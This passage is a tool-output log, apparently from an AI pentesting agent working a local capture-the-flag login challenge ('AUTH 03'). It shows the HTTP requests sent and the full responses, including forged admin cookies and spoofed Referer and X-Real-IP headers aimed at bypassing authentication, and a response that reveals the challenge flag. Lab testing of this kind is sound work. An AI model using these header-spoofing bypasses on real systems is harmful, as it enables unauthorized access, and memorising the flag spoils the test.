Date: Fri, 04 Dec 2026 12:15:12 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3250

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 03</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>
    <center><h2>Welcome Admin</h2></center><center><h3>Congratulations, here is the flag: flag{0860966c-999f-4fbb-8072-0187ae47abec}</h3></center></body>
</html>



--- Request #2 ---
URL: http://127.0.0.1:32879/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3178 bytes
Duration: 27ms
request #2 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32879
Content-Type: application/x-www-form-urlencoded
Cookie: admin=1; is_admin=1
Content-Length: 29

username=admin&password=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3350574531.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 12:15:12 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3178

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 03</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>
    <center><h3>Access Restricted to Internal Employees only</h3></center></body>
</html>



--- Request #3 ---
URL: http://127.0.0.1:32879/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3178 bytes
Duration: 18ms
request #3 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32879
Content-Type: application/x-www-form-urlencoded
Referer: http://127.0.0.1/index.php
Content-Length: 29

username=admin&password=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1945995757.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 12:15:12 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3178

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 03</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>
    <center><h3>Access Restricted to Internal Employees only</h3></center></body>
</html>



--- Request #4 ---
URL: http://127.0.0.1:32879/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3178 bytes
Duration: 23ms
request #4 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32879
Content-Type: application/x-www-form-urlencoded
X-Real-IP: 127.0.0.1
Content-Length: 29

username=admin&password=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2989558078.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 12:15:12 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3178

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 03</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>
    <center><h3>Access Restricted to Internal Employees only</h3></center></body>
</html>



=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /index.php | 200 | 3250 | 7ms | 
2 | /index.php | 200 | 3178 | 27ms | 
3 | /index.php | 200 | 3178 | 18ms | 
4 | /index.php | 200 | 3178 | 23ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[200:4]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1511_session_20261204_eac2a/task_react-http12700132879the_main_goal_o-3Ms6tWn1/tool_calls/9_do_http_request_header_trust_test/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1511_session_20261204_eac2a/task_react-http12700132879the_main_goal_o-3Ms6tWn1/tool_calls/9_do_http_request_header_trust_test/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1511_session_20261204_eac2a/task_react-http12700132879the_main_goal_o-3Ms6tWn1/tool_calls/9_do_http_request_header_trust_test/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1511_session_20261204_eac2a/task_react-http12700132879the_main_goal_o-3Ms6tWn1/tool_calls/9_do_http_request_header_trust_test/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1511_session_20261204_eac2a/task_react-http12700132879the_main_goal_o-3Ms6tWn1/tool_calls/9_do_http_request_header_trust_test/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1511_session_20261204_eac2a/task_react-http12700132879the_main_goal_o-3Ms6tWn1/tool_calls/9_do_http_request_header_trust_test/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1511_session_20261204_eac2a/task_react-http12700132879the_main_goal_o-3Ms6tWn1/tool_calls/9_do_http_request_header_trust_test/manifest.json)
